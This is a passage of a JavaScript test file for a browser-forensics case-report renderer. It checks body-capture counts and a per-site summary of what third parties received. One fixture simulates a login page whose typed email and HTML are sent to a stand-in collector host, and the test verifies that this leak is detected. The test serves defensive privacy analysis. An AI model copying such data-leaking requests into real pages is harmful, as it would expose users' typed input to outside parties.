  assert.ok(/Request bodies 5 requests sent a body: 2 kept in full, 1 kept up to the size limit, 2 not given by DevTools \(1 of them kept from the network layer\)\. 1 more was sent as a stream the recorder could not read\./.test(txt), 'request bodies: ' + (txt.match(/Request bodies.{0,260}/) || [''])[0]);
  assert.ok(/Response bodies 2 kept, 1 partial, 1 not available, 1 not asked for under the capture settings\./.test(txt), 'response bodies: ' + (txt.match(/Response bodies.{0,160}/) || [''])[0]); }
console.log('case-report bodies kept and missed are counted ok');
// What each recipient received was spread over three sections (Observations, Values, Indicators),
// so a privacy finding had to put it together by hand. The Network section now has one row per other site that received something the
// case can name: its requests and the bytes sent in bodies, the fields whose typed text it got, the page content and the stored values.
{ const t9 = Date.UTC(2026, 11, 14, 3, 0, 0); let q = 0; const e9 = (ms, type, extra) => ({ type, event_id: 'CASE-W-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t9 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://shop.example/login', ...extra });
  const field = { tag: 'INPUT', attributes: { type: 'email', name: 'email' }, accessible_name: 'Email' }; const typed = 'analyst@corp.example'; const evs = [e9(0, 'session-start', {}), e9(10, 'analyst-navigation', { url: 'https://shop.example/login' }), e9(100, 'network-request', { request_id: 'D1', method: 'GET', resource_type: 'Document', url: 'https://shop.example/login' }), e9(150, 'did-navigate', { url: 'https://shop.example/login', http_response_code: 200 })];
  for (let k = 1; k <= 8; k++) { evs.push(e9(1000 + k * 300, 'keydown', { target: field, key: typed[k - 1], is_trusted: true })); evs.push(e9(1001 + k * 300, 'input', { target: field, is_trusted: true, field: { name: 'email', type: 'email', value: typed.slice(0, 12 + k), value_length: 12 + k, sensitive: false } })); }
  evs.push(e9(4000, 'network-request', { request_id: 'C1', method: 'GET', resource_type: 'Image', url: 'https://collector.other.test/k?v=' + encodeURIComponent(typed) }));
  evs.push(e9(4500, 'network-request', { request_id: 'C2', method: 'POST', resource_type: 'Fetch', url: 'https://collector.other.test/dom', has_post_data: true, post_data: '{"html":"<!DOCTYPE html><html><body>' + 'x'.repeat(3000) + '</body></html>"}' }));
  evs.push(e9(4600, 'network-request', { request_id: 'S1', method: 'POST', resource_type: 'Fetch', url: 'https://api.shop.example/save', has_post_data: true, post_data: 'q=' + encodeURIComponent(typed) }));
  const txt = renderCaseReport({ case_id: 'CASE-W', original_url: 'https://shop.example/login', mode: 'full', created_utc: new Date(t9).toISOString() }, evs, [], {}).replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
  const part = (txt.match(/What each other site received (.*?)(Values seen leaving the page|Requests that failed|What the columns mean|$)/) || [])[1] || '';
  assert.ok(/collector\[\.\]other\[\.\]test 2 requests, 3,0\d\d bytes in bodies Email page HTML/.test(part), 'the row for the other site: ' + part.slice(0, 300));
  assert.ok(!/api\[\.\]shop\[\.\]example/.test(part), 'the page\u2019s own site is not in it: ' + part.slice(-400)); }
console.log('case-report what each other site received ok');
